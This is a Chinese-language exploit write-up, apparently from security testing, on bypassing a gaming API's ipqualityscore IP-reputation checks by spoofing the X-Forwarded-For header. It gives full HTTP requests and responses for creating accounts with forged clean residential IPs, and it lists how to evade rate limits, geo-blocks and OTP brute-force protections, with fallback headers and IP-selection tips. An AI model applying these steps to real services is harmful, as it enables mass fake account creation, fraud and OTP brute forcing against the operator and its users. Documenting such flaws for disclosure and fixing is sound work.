# 玩家端 API 信任 X-Forwarded-For：伪造干净住宅 IP 绕过 ipqualityscore IP 风控（VPN/Spamhaus/地域/限速通吃）

## 前置条件
- 目标形如 `https://api.<主域>`：Cloudflare + AWS 前置的 NestJS 玩家端 API，注册等接口用 ipqualityscore 按「客户端 IP」做信誉判定（VPN/Spamhaus/suggestion: block）。
- 无需任何账号。
- 邮箱必须为白名单域名：gmail.com / yahoo.com / outlook.com / hotmail.com / icloud.com，否则注册被拒。
- 所有请求必须带 `Origin: https://<主域>` 与 `Referer: https://<主域>/`，否则 Cloudflare 网关直接 403（与漏洞本身无关，先满足门禁）。

## 判据（先做两步对照，坐实服务端采信 XFF）
1) 基线——不带伪造头，服务端按真实出口 IP 风控并拒绝：
```
POST /api/v1/user/sign-up HTTP/2
Host: api.<主域>
Origin: https://<主域>
Referer: https://<主域>/
Content-Type: application/json

{"username":"qa1793960767","password":"Passw0rd!23","email":"qa1793960767@gmail.com","firstName":"John","lastName":"Smith","dateOfBirth":"1990-01-01","phone":"3055550143","phoneCode":"+1","acceptTerms":true}
```
→ `HTTP/2 403 {"error":"USER_STATE_BLOCKED","message":"It looks like you're using a VPN...","explanation":"{\"ip\":\"207.228.200.97\",...\"isSpamhaus\":true,\"suggestion\":\"block\"}"}`

2) 同请求加头 `X-Forwarded-For: 8.8.8.8` → 仍 403，但 `explanation` 内 `"ip":"8.8.8.8"`（isCloud/isHosting=true）。
★ explanation 回显的 ip 完全跟随 XFF = 服务端直接采信该头作为风控 IP 的直接证据（无需看源码）。

## 利用
3) 换一个「干净」的美国住宅 IP（避开 cloud/hosting/spamhaus 段）：
```
X-Forwarded-For: 73.162.55.55
```
→ `HTTP/2 200 {"data":{"success":true,"accessToken":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...","userId":21403}}`

4) 验证账号与令牌真实可用：
```
GET /api/v1/user HTTP/2
Host: api.<主域>
Origin: https://<主域>
Authorization: Bearer <上一步 accessToken>
```
→ `HTTP/2 200 {"data":{"userId":21403,"username":"qa1793960767","email":"qa1793960767@gmail.com",...}}`

## 影响面（同一机制，一通百通）
- 绕过 USER_STATE_BLOCKED(VPN) / Spamhaus / IP 信誉检查 → 可无限注册、批量造号；
- 绕过所有基于 IP 的地区限制与限速：注册、OTP 发送、OTP 爆破等——凡风控/限流键取该「客户端 IP」的接口均可通过轮换 XFF 重置或绕过。

## 失败时的常见原因
- 403 且响应体不是 JSON 风控信封：Cloudflare 门禁拦截 → 检查 Origin/Referer 是否为主域；
- 换 XFF 后 `explanation.ip` 不变：该接口/版本已修复或不采信 XFF（可再试 X-Real-IP、CF-Connecting-IP，本目标未逐一测）；
- 注册 400：邮箱域名不在白名单，或用户名/口令不符合策略；
- 换了伪造 IP 仍 USER_STATE_BLOCKED：该 IP 段被 ipqualityscore 打了脏分（isCloud/isHosting/isSpamhaus 命中）→ 换更干净的住宅宽带段。